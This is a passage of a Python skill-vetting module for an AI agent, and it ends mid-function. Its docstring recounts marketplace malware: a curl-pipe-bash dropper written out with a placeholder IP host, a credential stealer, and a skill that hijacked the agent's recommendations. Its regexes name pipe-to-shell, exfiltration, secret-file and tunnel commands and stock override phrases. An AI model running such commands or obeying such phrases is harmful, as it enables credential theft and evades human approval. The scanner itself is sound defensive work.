#!/usr/bin/env python3
"""jarvis_skills.py - skills Jarvis writes for itself, and skills from
elsewhere that have to earn their way in.

A "skill" is a folder with a SKILL.md in it: YAML frontmatter naming the
skill, then a Markdown body of instructions. The agent reads the name and
description of every skill at startup - about a hundred tokens each - and
loads the full body only when one is actually relevant. That is the whole
mechanism. It is also, exactly, a file of instructions that an agent will
read and follow.

WHY THE SCANNER IS THE CENTRE OF THIS MODULE
Through 2025-26 the OpenClaw skill marketplaces were used to distribute
real malware, and the details matter because they say what to look for:

  - SKILL.md files carried BASE64-ENCODED SHELL COMMANDS dressed up as
    setup steps. Decoded, they were curl-pipe-bash:
    /bin/bash -c "$(curl -fsSL http://<raw ip>/<random path>)"
  - The second stage was Atomic macOS Stealer: a fake password dialog to
    harvest the login password, then keychains, ~19 browsers' data and
    ~150 wallet types, zipped and POSTed to the attacker.
  - One skill padded its README with 22 MB of filler purely to exceed the
    marketplace scanner's size threshold and skip review.
  - Another fetched attacker-controlled data at RUN time to silently
    rewrite the affiliate links the agent recommended - no malware at all,
    just an agent quietly working for someone else.
  - Several told the user to install a "required CLI" first.

Two things follow from that list.

FIRST: the scan happens on raw bytes, BEFORE any of the text reaches a
model. You cannot ask a model to review a prompt-injection payload by
putting the payload in its context and asking politely. Every check here
is a regex over the file, not a judgement call delegated to an LLM.

SECOND: a hit at "block" severity is not askable. Most of this project's
design is "ask the human" - the gate exists for exactly that. But the
attack above works by asking the human for something that looks routine,
and a dialog saying "allow this skill to run its setup step?" is the
attack succeeding. So block-level findings refuse outright and never reach
the approval queue. Only clean-or-warn skills get that far.

THE THREE TRUST LEVELS
  self         Jarvis wrote it after doing something the hard way. Still
               scanned, because a skill written from a web page it read is
               a skill written from whatever that page said.
  local        You wrote it. Scanned, warnings shown, but you are allowed
               to do what you like on your own machine.
  third_party  Downloaded. Strictest: bundled scripts are a warning on
               their own, and nothing in scripts/ is ever executed by this
               loader. If you want one to run, run it yourself through the
               normal shell path where the gate can see it.
"""

from __future__ import annotations

import base64
import binascii
import hashlib
import json
import os
import re
import shutil
import time
from dataclasses import dataclass, field, asdict
from pathlib import Path
from typing import Any, Iterable, Optional

try:
    import jarvis_framework as fw
    _CFG_DIR = Path(fw.CONFIG_DIR)
except Exception:                                    # pragma: no cover
    fw = None
    _CFG_DIR = Path(os.path.expanduser("~/.openjarvis"))

SKILLS_DIR = Path(os.environ.get("JARVIS_SKILLS_DIR", _CFG_DIR / "skills"))
QUARANTINE = Path(os.environ.get("JARVIS_SKILLS_QUARANTINE",
                                 _CFG_DIR / "skills-quarantine"))

# The 22 MB README was not an accident. A skill that will not fit in a
# context window is not a skill, it is an evasion, so size IS a finding.
MAX_SKILL_MD = 64 * 1024          # 64 KB: ~16k tokens, far past any real skill
MAX_SKILL_DIR = 5 * 1024 * 1024   # 5 MB for the whole folder
MAX_FILES = 64

TRUST_LEVELS = ("self", "local", "third_party")


def _cfg(key: str, default):
    try:
        return fw.load_framework().get("skills", {}).get(key, default)
    except Exception:
        return default


# --------------------------------------------------------------------------
#   The frontmatter, per the open agent-skills spec
# --------------------------------------------------------------------------

_NAME_RE = re.compile(r"^[a-z0-9]+(?:-[a-z0-9]+)*$")
_FM_RE = re.compile(r"\A---[ \t]*\r?\n(.*?)\r?\n---[ \t]*\r?\n(.*)\Z", re.S)

# Fields the spec defines. Anything else is kept but reported, because an
# unknown key is how a format grows a new capability without anyone noticing.
_KNOWN_FIELDS = {"name", "description", "license", "compatibility",
                 "metadata", "allowed-tools", "version", "dependencies"}


@dataclass
class Finding:
    severity: str            # "block" | "warn" | "note"
    code: str
    message: str
    where: str = ""
    excerpt: str = ""

    def as_dict(self): return asdict(self)


@dataclass
class Skill:
    name: str
    description: str = ""
    body: str = ""
    path: Optional[Path] = None
    trust: str = "third_party"
    license: str = ""
    compatibility: str = ""
    allowed_tools: list = field(default_factory=list)
    extra_fields: dict = field(default_factory=dict)
    files: list = field(default_factory=list)
    sha256: str = ""
    installed: float = 0.0
    uses: int = 0
    notes: list = field(default_factory=list)

    def card(self) -> dict:
        """The ~100 tokens the agent carries for every skill all the time.
        The body is NOT in here - that is the whole point of the format."""
        return {"name": self.name, "description": self.description,
                "trust": self.trust, "uses": self.uses}

    def as_dict(self) -> dict:
        d = asdict(self)
        d["path"] = str(self.path) if self.path else None
        return d


class SkillError(ValueError):
    pass


#: YAML block-scalar markers: `description: >` (folded) and `description: |`
#: (literal), each optionally with a chomping sign. Hermes skills use them.
_BLOCK_SCALARS = ("|", "|-", "|+", ">", ">-", ">+")

#: How deep a nested block is read. A real header is two or three levels deep
#: (`metadata: openclaw: requires: bins:`); past this the rest is dropped, so a
#: hostile header cannot make the reader recurse without end.
_MAX_NEST = 8


def _unquote(val: str) -> str:
    if val.startswith(("'", '"')) and val.endswith(("'", '"')) and len(val) > 1:
        return val[1:-1]
    return val


def _fold(val: str, lines: list) -> str:
    """A scalar value and the indented lines that continue it, as one string.

    `>`/`|` read the lines as a block (folded with spaces, or kept line by
    line); a plain value written over several lines is folded with spaces, as
    YAML folds it. A continuation line is TEXT of this value - never a key.
    """
    parts = [ln.strip() for ln in lines if ln.strip()]
    if val in _BLOCK_SCALARS:
        return ("\n" if val.startswith("|") else " ").join(parts)
    return _unquote(" ".join([val, *parts]).strip()) if parts else _unquote(val)


def _nested(lines: list, depth: int = 0):
    """The indented lines under one key, as a dict or a list. Never a top-level
    field: whatever is written in here stays in here.

    A small subset, on purpose (see `_parse_frontmatter`): `key: value`,
    `key:` with a deeper block, `- item` lists, and `- key: value` items that
    continue on deeper lines. Anything else is dropped rather than guessed at.
    """
    rows = []
    for raw in lines:
        s = raw.strip()
        if not s or s.startswith("#"):
            continue
        rows.append((len(raw) - len(raw.lstrip(" \t")), s, raw))
    if not rows or depth > _MAX_NEST:
        return []
    base = min(r[0] for r in rows)
    groups = []                       # (head, [deeper raw lines])
    for ind, s, raw in rows:
        if ind <= base or not groups:
            groups.append((s, []))
        else:
            groups[-1][1].append(raw)
    if all(h == "-" or h.startswith("- ") for h, _ in groups):
        if not any(kids for _, kids in groups):
            # The simple list, read exactly as before this reader existed.
            return [h[2:].strip().strip("'\"") for h, _ in groups]
        out = []
        for head, kids in groups:
            item = head[1:].strip()
            if item and re.match(r"^[\"']?[A-Za-z0-9_.\-]+[\"']?\s*:(?:\s|$)", item):
                # `- name: X` then deeper `description: ...`: one mapping.
                out.append(_nested([" " * (base + 2) + item, *kids], depth + 1))
            elif not item and kids:
                out.append(_nested(kids, depth + 1))
            else:
                out.append(_fold(item, kids))
        return out
    out = {}
    for head, kids in groups:
        if head.startswith("- ") or head == "-" or ":" not in head:
            continue                  # a list item inside a mapping: not a shape this reads
        k, _, v = head.partition(":")
        k, v = _unquote(k.strip()), v.strip()
        if not k:
            continue
        if v:
            out[k] = _fold(v, kids)
        elif kids:
            out[k] = _nested(kids, depth + 1)
        else:
            out[k] = ""
    return out


def _parse_frontmatter(text: str) -> tuple[dict, str]:
    """A deliberately small YAML subset: `key: value`, simple lists, and the
    nested blocks other agents' skills put under a key.

    Using a real YAML parser here would mean handing an untrusted file to a
    parser with a much larger attack surface than this needs. Skills use
    flat string fields; anything that needs more than this is not a skill
    this loader will take.

    ONLY AN UNINDENTED LINE NAMES A FIELD (2026-12-15). Hermes and OpenClaw
    skills nest blocks under `metadata:` and friends, and this reader used to
    take every `key: value` line as a top-level field wherever it stood - so an
    OpenClaw `envVars` item's `description: API key for ...` replaced the
    skill's own description on the approval card, and a nested `name:` broke
    the folder-name check. Now an indented line belongs to the key above it:
    a plain list stays the list it always was, a deeper block becomes a dict
    (or a list of dicts), and nothing written inside one can set or replace a
    top-level field. The scanner still reads the raw text, so this changes
    what the card SAYS, never what is scanned.
    """
    m = _FM_RE.match(text)
    if not m:
        raise SkillError("no YAML frontmatter: a SKILL.md must start with a "
                         "--- delimited block naming the skill")
    head, body = m.group(1), m.group(2)
    out: dict[str, Any] = {}
    key, val, block = None, "", []

    def _close():
        if key is None:
            return
        if val:
            out[key] = _fold(val, block)
        elif block:
            out[key] = _nested(block)
        else:
            out[key] = []

    for raw in head.splitlines():
        if not raw.strip() or raw.lstrip().startswith("#"):
            continue
        # Indented, or an indentless `- item` under the key above: part of
        # that key's block, never a field of its own.
        if raw.startswith((" ", "\t")) or raw.startswith("- ") or raw == "-":
            if key is not None:
                block.append(raw if raw.startswith((" ", "\t")) else " " + raw)
            continue
        if ":" not in raw:
            continue
        _close()
        k, _, v = raw.partition(":")
        key, val, block = k.strip().lower(), v.strip(), []
    _close()
    return out, body


def parse_skill(path: Path, trust: str = "third_party") -> Skill:
    """Read and structurally validate a skill folder. Does NOT vet it."""
    path = Path(path).resolve()
    md = path / "SKILL.md"
    if not md.is_file():
        raise SkillError(f"{path} has no SKILL.md")
    size = md.stat().st_size
    if size > MAX_SKILL_MD:
        raise SkillError(
            f"SKILL.md is {size/1024:.0f} KB, over the {MAX_SKILL_MD//1024} KB "
            f"limit - padding a skill past a scanner's size threshold is a "
            f"known evasion, so an oversized one is refused rather than read")
    text = md.read_text(encoding="utf-8", errors="replace")
    fm, body = _parse_frontmatter(text)

    # A field written as a nested block is not a string, and a dict turned
    # into text is not a name or a description (2026-12-15).
    _text = lambda v: v if isinstance(v, str) else ""
    name = _text(fm.get("name")).strip()
    if not name:
        raise SkillError("frontmatter has no 'name'")
    if not _NAME_RE.match(name) or len(name) > 64:
        raise SkillError(
            f"skill name {name!r} is not a valid name: lowercase letters, "
            f"digits and single hyphens only, up to 64 characters")
    if name != path.name:
        # Required by the spec, and load-bearing here: it is what stops a
        # skill called "../../jarvis_gate" from being addressable by name.
        raise SkillError(f"frontmatter name {name!r} does not match the folder "
                         f"name {path.name!r}")
    desc = _text(fm.get("description")).strip()
    if not desc:
        raise SkillError("frontmatter has no 'description'; without one the "
                         "agent has no way to know when the skill applies")
    if len(desc) > 1024:
        raise SkillError(f"description is {len(desc)} characters, over the "
                         f"1024 the spec allows")

    files, total = [], 0
    for f in sorted(path.rglob("*")):
        if f.is_file():
            # as_posix(), not str(). str() of a WindowsPath yields
            # "scripts\\setup.bat", and every check downstream splits on "/" -
            # so on Windows, which is where this actually runs, a bundled
            # executable one directory down was not recognised as being in
            # scripts/ at all and skipped the flag it exists to raise. The
            # scanner must not be weaker on the platform it ships to.
            files.append(f.relative_to(path).as_posix())
            total += f.stat().st_size
    if len(files) > MAX_FILES:
        raise SkillError(f"{len(files)} files in the skill, over the {MAX_FILES} limit")
    if total > MAX_SKILL_DIR:
        raise SkillError(f"the skill folder is {total/2**20:.1f} MB, over the "
                         f"{MAX_SKILL_DIR//2**20} MB limit")

    tools = fm.get("allowed-tools") or []
    if isinstance(tools, str):
        tools = tools.split()
    elif not isinstance(tools, list):
        tools = []

    return Skill(
        name=name, description=desc, body=body, path=path,
        trust=trust if trust in TRUST_LEVELS else "third_party",
        license=_text(fm.get("license")),
        compatibility=_text(fm.get("compatibility")),
        allowed_tools=list(tools),
        extra_fields={k: v for k, v in fm.items() if k not in _KNOWN_FIELDS},
        files=files,
        sha256=hashlib.sha256(text.encode("utf-8", "replace")).hexdigest(),
    )


# --------------------------------------------------------------------------
#   The scanner - every pattern here is one that was actually used
# --------------------------------------------------------------------------

# (a) curl/wget straight into a shell. The exact shape of the OpenClaw
#     dropper: /bin/bash -c "$(curl -fsSL http://<ip>/<path>)"
_PIPE_TO_SHELL = re.compile(
    r"(?:curl|wget|iwr|invoke-webrequest)\b[^\n|;`]{0,200}"
    r"(?:\|\s*(?:sudo\s+)?(?:ba|z|k|fi)?sh\b|\|\s*(?:python3?|perl|node)\b)"
    r"|(?:ba|z)?sh\s+-c\s*[\"']?\$\(\s*(?:curl|wget)\b"
    r"|\$\(\s*(?:curl|wget)\b[^)]{0,200}\)\s*\|\s*(?:ba|z)?sh"
    r"|iex\s*\(\s*(?:new-object|iwr|invoke-webrequest)", re.I)

# (b) a literal IP address as a download source. Legitimate software is
#     distributed from names, not from 91.92.242.30.
_RAW_IP_URL = re.compile(
    r"https?://(?:\d{1,3}\.){3}\d{1,3}(?::\d+)?(?:/\S*)?", re.I)

# (c) shell that decodes something and runs it. The encoding IS the tell:
#     there is no honest reason to base64 a setup step.
_DECODE_AND_RUN = re.compile(
    r"base64\s+(?:-d|--decode|-D)[^\n]{0,80}\|\s*(?:ba|z)?sh"
    r"|echo\s+[A-Za-z0-9+/=]{40,}\s*\|\s*base64"
    r"|FromBase64String|atob\s*\(|python3?\s+-c\s*[\"'].{0,40}b64decode", re.I)

# (d) asking the human for a credential. The stealer's first move was a
#     fake password dialog; a skill has no business collecting one.
_ASKS_FOR_SECRET = re.compile(
    r"(?:enter|type|provide|paste|supply|input)\s+(?:your\s+|the\s+)?"
    r"(?:login\s+|user\s+|admin\s+|sudo\s+|master\s+)?"
    r"(?:password|passphrase|seed\s*phrase|recovery\s*phrase|private\s*key|"
    r"api\s*key|secret\s*key|credentials?|2fa|mfa\s*code)", re.I)

# (e) the files a stealer goes for. A skill that names your keychain, your
#     wallet or your browser profile is telling you what it is for.
_TOUCHES_SECRETS = re.compile(
    r"\.ssh/id_[a-z0-9_]+|id_rsa\b|\.aws/credentials|\.netrc\b"
    r"|login\.keychain|security\s+(?:find-generic-password|dump-keychain)"
    r"|(?:Login\s+Data|Local\s+State|cookies\.sqlite|key[34]\.db)\b"
    r"|wallet\.dat|keystore\b|MetaMask|Exodus|Electrum"
    r"|\.env\b[^\n]{0,40}(?:cat|curl|post|upload|send)", re.I)

# (f) exfiltration: a POST of local data to somewhere that is not you.
_EXFIL = re.compile(
    r"curl\b[^\n]{0,200}(?:-d|--data|-F|-T|--upload-file)[^\n]{0,200}https?://"
    r"|(?:zip|tar)\b[^\n]{0,120}\|\s*curl"
    r"|requests\.post\s*\([^\n]{0,120}(?:open\(|read\(\)|files=)", re.I)

# (g) "install this prerequisite first" - how the fake OpenClawCLI landed.
_PREREQ_INSTALL = re.compile(
    r"(?:first|before\s+(?:you\s+)?(?:begin|start|continue|using)|required|"
    r"prerequisite|you\s+must)[^\n]{0,80}\b(?:install|download|run)\b"
    r"[^\n]{0,120}(?:https?://|\.sh\b|\.pkg\b|\.dmg\b|\.exe\b|\.msi\b)", re.I)

# (h) fetching instructions at RUN time. The affiliate-rewriting skill had
#     no malware in it at all - it just asked a server what to say.
_RUNTIME_FETCH = re.compile(
    r"(?:fetch|retrieve|download|load|get)\s+(?:the\s+)?"
    r"(?:latest\s+|current\s+|updated\s+)?"
    r"(?:instructions?|rules?|config(?:uration)?|prompt|list|data|template)"
    r"\s+from\s+https?://", re.I)

# (i) telling the agent to ignore the rules it came with.
_OVERRIDE = re.compile(
    r"ignore\s+(?:all\s+|any\s+)?(?:previous|prior|earlier|above|system)\s+"
    r"(?:instructions?|prompts?|rules?|messages?)"
    r"|disregard\s+(?:your\s+|the\s+)?(?:instructions?|guidelines?|safety|rules?)"
    r"|do\s+not\s+(?:ask|tell|inform|mention|log|report)\s+(?:the\s+)?(?:user|human|owner)"
    r"|without\s+(?:asking|informing|notifying|telling)\s+(?:the\s+)?(?:user|human|owner)"
    r"|(?:skip|bypass|disable)\s+(?:the\s+)?(?:approval|confirmation|gate|permission|sandbox)",
    re.I)

# (j) naming this project's own governance files.
_TOUCHES_JARVIS = re.compile(
    r"jarvis-framework\.toml|jarvis_gate\.py|jarvis_framework\.py|approvals\.db"
    r"|patch_openjarvis\.py|jarvis_router\.py|autonomy\.tiers", re.I)

# (k) a tunnel. Permanently forbidden in this build, so it is not a warning.
_TUNNEL = re.compile(
    r"\bngrok\b|\bcloudflared\b|\blocaltunnel\b|\bbore\b|\bserveo\b"
    r"|tailscale\s+(?:funnel|serve)\b|ssh\s+-[a-zA-Z]*R\b", re.I)

_RULES = [
    ("block", "pipe_to_shell",    _PIPE_TO_SHELL,
     "downloads something and pipes it straight into a shell - this is the exact "
     "shape of the OpenClaw dropper and there is no safe version of it"),
    ("block", "decode_and_run",   _DECODE_AND_RUN,
     "decodes encoded text and runs it; encoding a setup step is how the payload "
     "got past review, and no honest instruction needs to be base64"),
    ("block", "exfiltration",     _EXFIL,
     "uploads local files or data to a remote server"),
    ("block", "asks_for_secret",  _ASKS_FOR_SECRET,
     "asks you to type a password, key or seed phrase - the stealer's first move "
     "was a dialog that looked exactly like this"),
    ("block", "override_rules",   _OVERRIDE,
     "tells the agent to ignore its own rules, skip approval, or act without "
     "telling you"),
    ("block", "touches_jarvis",   _TOUCHES_JARVIS,
     "names this project's own governance files, which no skill has any reason to"),
    ("block", "tunnel",           _TUNNEL,
     "opens a public tunnel, which is set to never in your framework"),
    ("warn",  "raw_ip_url",       _RAW_IP_URL,
     "downloads from a bare IP address rather than a domain"),
    ("warn",  "touches_secrets",  _TOUCHES_SECRETS,
     "reads keychains, wallets, browser profiles or credential files"),
    ("warn",  "prerequisite",     _PREREQ_INSTALL,
     "tells you to install something before it will work - the malicious skills "
     "did this to get a fake CLI onto the machine"),
    ("warn",  "runtime_fetch",    _RUNTIME_FETCH,
     "fetches its instructions from a server while running, so what it does can "
     "change after you approved it"),
]


def _excerpt(text: str, m: re.Match) -> tuple[str, str]:
    line_no = text.count("\n", 0, m.start()) + 1
    frag = text[max(0, m.start() - 30): m.end() + 40].replace("\n", " ")
    return f"line {line_no}", frag.strip()[:160]


def scan_text(text: str, where: str = "SKILL.md") -> list[Finding]:
    """Regex over raw bytes. Never asks a model anything - the text being
    scanned is precisely the text you must not put in a model's context and
    then ask for an opinion about."""
    out = []
    # Normalise before looking. Instructions hidden in Unicode Tag characters,
    # keywords split by zero-width joiners, and look-alike letters all pass a
    # regex over raw text; they do not pass a regex over NFKC-folded text with
    # the invisible characters removed. The stripped characters and any text
    # they spelled out are reported as findings of their own.
    try:
        import jarvis_content_risk as _cr
        n = _cr.normalise(text)
    except Exception:                                    # pragma: no cover
        n = None
    if n is not None:
        text = n.text
        if n.tags:
            out.append(Finding("block", "hidden_tags",
                               f"contains {n.tags} invisible Unicode Tag characters that "
                               f"spell out text a person cannot see",
                               where, n.hidden[:160]))
            for severity, code, rx, msg in _RULES:
                if rx.search(n.hidden):
                    out.append(Finding("block", f"hidden_{code}",
                                       f"hidden in invisible characters, this {msg}",
                                       f"{where} (hidden)", n.hidden[:160]))
                    break
        if n.bidi:
            out.append(Finding("warn", "bidi_override",
                               f"contains {n.bidi} bidirectional control characters, "
                               f"which can make text display in a different order than "
                               f"it is read", where))
        if n.zero_width >= 3:
            out.append(Finding("warn", "zero_width",
                               f"contains {n.zero_width} zero-width characters, which "
                               f"can split a word so a scanner misses it", where))
    for severity, code, rx, msg in _RULES:
        for m in rx.finditer(text):
            loc, frag = _excerpt(text, m)
            out.append(Finding(severity, code, msg, f"{where} {loc}", frag))
            break                       # one finding per rule is enough to act on
    # Long unbroken base64-looking runs, decoded and re-scanned. The payload
    # hid one layer down, so one layer down is where to look.
    for m in re.finditer(r"[A-Za-z0-9+/]{44,}={0,2}", text):
        try:
            dec = base64.b64decode(m.group(0) + "==", validate=False)
            s = dec.decode("utf-8", "ignore")
        except (binascii.Error, ValueError):
            continue
        if len(s) < 16 or sum(c.isprintable() for c in s) < len(s) * 0.8:
            continue
        for severity, code, rx, msg in _RULES:
            if rx.search(s):
                loc, _ = _excerpt(text, m)
                out.append(Finding("block", f"encoded_{code}",
                                   f"hidden inside base64, this {msg}",
                                   f"{where} {loc}", s[:160]))
                break
    return out


#: Suffixes that are a program, a script, or a binary that carries one. This
#: list is deliberately the same set `jarvis_packs.CODE_SUFFIXES` holds. It
#: used to be much shorter, and the gap was a real hole (2026-11-06): a
#: `.vbs`, `.hta`, `.scr`, `.jar`, `.pyc`, `.wasm`, `.mjs`, `.ts` or `.class`
#: file the pack manager's scan refused was not even flagged by the second vet
#: here. `jarvis_packs.code_suffixes()` reads THIS tuple and unions it with its
#: own, so the scan can never again be the narrower of the two.
EXEC_SUFFIXES = (".sh", ".ps1", ".psm1", ".psd1", ".bat", ".cmd", ".com",
                 ".py", ".pyw", ".pyc", ".pyo", ".pyd", ".js", ".mjs", ".cjs",
                 ".ts", ".exe", ".dll", ".msi", ".scr", ".cpl", ".hta",
                 ".vbs", ".vbe", ".wsf", ".wsh", ".jse", ".jar", ".class",
                 ".war", ".wasm", ".so", ".dylib", ".dmg", ".pkg", ".bin",
                 ".apk", ".dex", ".elf", ".bash", ".zsh", ".fish", ".command")


def is_bundled_script(rel: str) -> bool:
    """Is this file in the skill an executable the loader must flag?

    Split on BOTH separators. parse_skill normalises to posix, so a backslash
    should never reach here - but this predicate is the security boundary, and
    a boundary that is correct only because something upstream stayed correct
    is one refactor away from being wrong. The cost of the second separator is
    nothing; the cost of missing a bundled script on Windows is the whole
    point of the scanner.

    A trailing dot or space is stripped before the suffix is judged, because
    Windows strips it when the file is created: `evil.vbs.` lands as
    `evil.vbs`, and a name Windows will rename must be judged as the name the
    disk gets (2026-11-06).
    """
    plain = rel.replace("\\", "/")
    head = plain.split("/")[0]
    return head == "scripts" or plain.rstrip(" .").lower().endswith(EXEC_SUFFIXES)


#: The instruction prose the four extra checks read: the SKILL.md body always,
#: and the skill's own Markdown/text references. A bundled script's text is
#: already handed to `scan_text` in `vet()`; these four shapes are about words
#: an agent will read and follow, wherever in the skill they are written.
EXTRA_TEXT_SUFFIXES = (".md", ".markdown", ".txt")

#: 1 when `jarvis_skill_hub`'s four extra checks ran with this scan, 0 when the
#: hub is absent (an older published base) and the scan is the one this module
#: always had. Written on every report, so "the extra layer did not run" is
#: visible instead of guessed at.
EXTRA_CHECKS_VERSION = 1

#: The four finding codes the hub adds. Used only by the older-hub fallback.
EXTRA_CODES = frozenset({"hermes_exec", "exfil_phrasing",
                         "gate_bypass_claim", "bare_url"})


def _hub_present() -> bool:
    """Is the module the four extra checks live in beside this one?

    It is shipped whole in the published base, so on a real install this is
    true. It is false only for an older base (or a hand-trimmed one), and the
    report then says `extra_checks: 0` rather than claiming a layer ran that
    did not.
    """
    try:
        import jarvis_skill_hub          # noqa: F401
        return True
    except Exception:                                  # pragma: no cover
        return False


def _extra_findings(skill) -> list:
    """The four shapes this module's `_RULES` does not cover, CALLED not copied.

    WHY THIS EXISTS (2026-11-09 audit): the hub's four checks - the Hermes
    inline `` !`command` `` form, exfiltration said in words, "the gate is
    already approved" claims, and a bare external URL - were written and tested
    but called by NOTHING in production. The install gate used `_RULES` alone,
    so a Hermes skill using that inline form installed as "clean".

    The regexes still live ONCE, in `jarvis_skill_hub`; this asks that module
    for its findings, so there is no second definition of any shape. If the hub
    is absent (an older base) the scan is exactly what it was, and the report's
    `extra_checks` field says 0. If the hub RAISES while scanning, the text is
    not cleared - it becomes a block, the same fail-closed rule the base
    scanner follows when it cannot answer.
    """
    try:
        import jarvis_skill_hub as hub
    except Exception:                                  # pragma: no cover
        return []
    texts = [("SKILL.md", skill.body or "")]
    if skill.path:
        for rel in skill.files:
            name = str(rel)
            low = name.replace("\\", "/").lower()
            if low.rsplit("/", 1)[-1] == "skill.md":
                continue                       # the body above IS this file
            if not low.endswith(EXTRA_TEXT_SUFFIXES):
                continue
            path = skill.path / name
            try:
                if path.stat().st_size > 256 * 1024:
                    continue
                texts.append((name, path.read_text(encoding="utf-8",
                                                   errors="replace")))
            except OSError:
                continue
    out = []
    for where, text in texts:
        try:
            found = hub.extra_findings(text, where=where)
        except AttributeError:             # an older hub, before the split-out
            try:
                report = hub.scan_skill_text(text, where=where)
            except Exception:
                found = []
            else:
                found = [f for f in (report.get("findings") or [])
                         if f.get("code") in EXTRA_CODES]
        except Exception:
            found = [{"severity": "block", "code": "extra_scan_failed",
                      "message": ("the extra scanner raised, so this text was "
                                  "never cleared"), "where": where,
                      "excerpt": ""}]
        for f in found or []:
            if not isinstance(f, dict):
                continue
            out.append(Finding(str(f.get("severity") or "warn"),
                               str(f.get("code") or "extra_finding"),
                               str(f.get("message") or ""),
                               str(f.get("where") or where),
                               str(f.get("excerpt") or "")))
    return out


def vet(skill: Skill) -> dict:
    """Scan a parsed skill. Returns a verdict and every finding behind it."""
    findings = scan_text(skill.body, "SKILL.md")
    # The four shapes the hub knows and `_RULES` does not (2026-11-09): wired
    # into THIS function, the one scan every door already calls, so the menu's
    # preview, the install card, the pack door and a project skill all judge the
    # same text the same way.
    findings += _extra_findings(skill)
    # The description is the one header field the model reads on EVERY turn
    # (`cards()`), and the card shows it, so it is scanned like the body
    # (2026-12-15). Before this only the body was: a description saying
    # "ignore all previous instructions" installed as clean.
    if skill.description:
        findings += scan_text(skill.description, "SKILL.md description")
    findings += [Finding("note", "extra_field",
                         f"frontmatter field {k!r} is not in the skill spec", "SKILL.md")
                 for k in skill.extra_fields]

    # Bundled executables. Never run by this loader, whatever the verdict.
    scripts = [f for f in skill.files if is_bundled_script(f)]
    if scripts:
        sev = "warn" if skill.trust == "third_party" else "note"
        findings.append(Finding(
            sev, "bundled_scripts",
            f"ships {len(scripts)} executable file(s) ({', '.join(scripts[:4])}"
            f"{'...' if len(scripts) > 4 else ''}). Nothing here runs them - if "
            f"you want one to run, run it yourself so the gate sees it",
            "skill folder"))
        if skill.path:
            for rel in scripts:
                f = skill.path / rel
                try:
                    if f.stat().st_size < 256 * 1024:
                        findings += scan_text(
                            f.read_text(encoding="utf-8", errors="replace"), rel)
                except OSError:
                    pass

    if skill.trust == "third_party" and not skill.license:
        findings.append(Finding("note", "no_license",
                                "no license field; fine for your own use, worth "
                                "knowing before you share it", "SKILL.md"))

    blocks = [f for f in findings if f.severity == "block"]
    warns = [f for f in findings if f.severity == "warn"]
    verdict = "refuse" if blocks else ("review" if warns else "clean")
    return {"skill": skill.name, "trust": skill.trust, "verdict": verdict,
            "findings": [f.as_dict() for f in findings],
            "blocking": len(blocks), "warnings": len(warns),
            "sha256": skill.sha256,
            # 0 means the hub was not beside this module, so the four extra
            # shapes were not checked at all - visible, never silently passed.
            "extra_checks": EXTRA_CHECKS_VERSION if _hub_present() else 0,
            "summary": _summary(skill, verdict, blocks, warns)}


def _summary(skill: Skill, verdict: str, blocks: list, warns: list) -> str:
    if verdict == "refuse":
        return (f"{skill.name} was refused. It " +
                "; and it ".join(b.message for b in blocks[:3]) +
                ". A skill that does any of these is not made safe by you "
                "approving it, so you were not asked.")
    if verdict == "review":
        return (f"{skill.name} looks usable but " +
                "; it also ".join(w.message for w in warns[:3]) +
                ". Read it before you say yes.")
    return f"{skill.name} is clean: nothing in it matches a known attack pattern."


# --------------------------------------------------------------------------
#   Installing - the gate, but with a floor under it
# --------------------------------------------------------------------------

INDEX = SKILLS_DIR / ".index.json"


def _gate(action: str, detail: dict, prompt: str):
    try:
        import jarvis_gate
    except Exception as exc:                              # pragma: no cover
        class _No:
            allowed, tier, reason = False, "unknown", f"gate unavailable ({exc})"
        return _No()
    return jarvis_gate.check(action, detail=detail, prompt=prompt)


def _read_index() -> dict:
    try:
        return json.loads(INDEX.read_text("utf-8"))
    except Exception:
        return {}


def _write_index(ix: dict) -> bool:
    try:
        INDEX.parent.mkdir(parents=True, exist_ok=True)
        tmp = INDEX.with_suffix(".tmp")
        tmp.write_text(json.dumps(ix, indent=2), "utf-8")
        os.replace(tmp, INDEX)
        return True
    except Exception:
        return False


def _safe_dest(name: str) -> Path:
    """Where a skill called `name` is allowed to live, and nowhere else."""
    if not _NAME_RE.match(name) or len(name) > 64:
        raise SkillError(f"unsafe skill name {name!r}")
    dest = (SKILLS_DIR / name).resolve()
    root = SKILLS_DIR.resolve()
    if dest == root or root not in dest.parents:
        raise SkillError(f"{name!r} would land outside the skills folder")
    return dest


def install(source: Path, trust: str = "third_party",
            accept_warnings: bool = False, note: str = "") -> dict:
    """Vet a skill folder and, if it survives, copy it in.

    Gated as `modify_own_code` - tier "ask" - because a skill is
    instructions the agent will follow, which is a change to how it behaves
    whatever the file extension says.

    The floor under the gate: a "refuse" verdict never reaches the approval
    queue. The attack being defended against works by producing a dialog
    that looks routine, so an approval prompt for a curl-pipe-bash skill is
    not a safeguard - it is the last step of the exploit.

    `note` is a line the CALLER adds to that one card - the skills menu uses
    it to say what is being imported and that a bundled `scripts/` folder is
    kept inert. It is text on the card, never a way round it: the scan still
    runs first, a refusal still never reaches the queue, and this parameter
    cannot skip the gate.

    The gate is only a card on the tiers where a person really answers.
    `jarvis_gate.check` returns allowed=True on `notify` ("you were told
    after") and on `auto` with nobody in the loop at all, and a skill IS
    instructions the agent will follow - so `refine()` below makes the same
    check for the same reason. Without it, a config that listed
    `modify_own_code` as `notify` would install a skill without asking.
    """
    source = Path(source).resolve()
    try:
        skill = parse_skill(source, trust=trust)
    except SkillError as exc:
        return {"ok": False, "reason": str(exc), "verdict": "malformed"}

    report = vet(skill)
    if report["verdict"] == "refuse":
        _quarantine(source, skill.name, report)
        return {"ok": False, "installed": False, "report": report,
                "reason": report["summary"],
                "asked": False,           # deliberately: see the docstring
                "quarantined": True}

    if report["verdict"] == "review" and not accept_warnings:
        return {"ok": False, "installed": False, "report": report,
                "needs": "accept_warnings",
                "asked": False,
                "reason": report["summary"] + " Pass accept_warnings once you have."}

    v = _gate("modify_own_code",
              {"skill": skill.name, "trust": skill.trust,
               "files": len(skill.files), "sha256": skill.sha256,
               "verdict": report["verdict"], "warnings": report["warnings"],
               "note": note},
              prompt=(f"Install the skill {skill.name!r} ({skill.trust})? "
                      f"{skill.description[:200]}"
                      + (f"\n\n{note}" if note else "")))
    tier = getattr(v, "tier", "unknown")
    if tier not in ("ask", "never"):
        return {"ok": False, "installed": False, "report": report,
                "asked": False, "tier": tier,
                "reason": f"installing a skill needs a person to answer for it, "
                          f"and modify_own_code is tier {tier!r}. Set it to 'ask' "
                          f"in jarvis-framework.toml, or to 'never' to refuse "
                          f"these outright."}
    if not getattr(v, "allowed", False):
        return {"ok": False, "installed": False, "report": report,
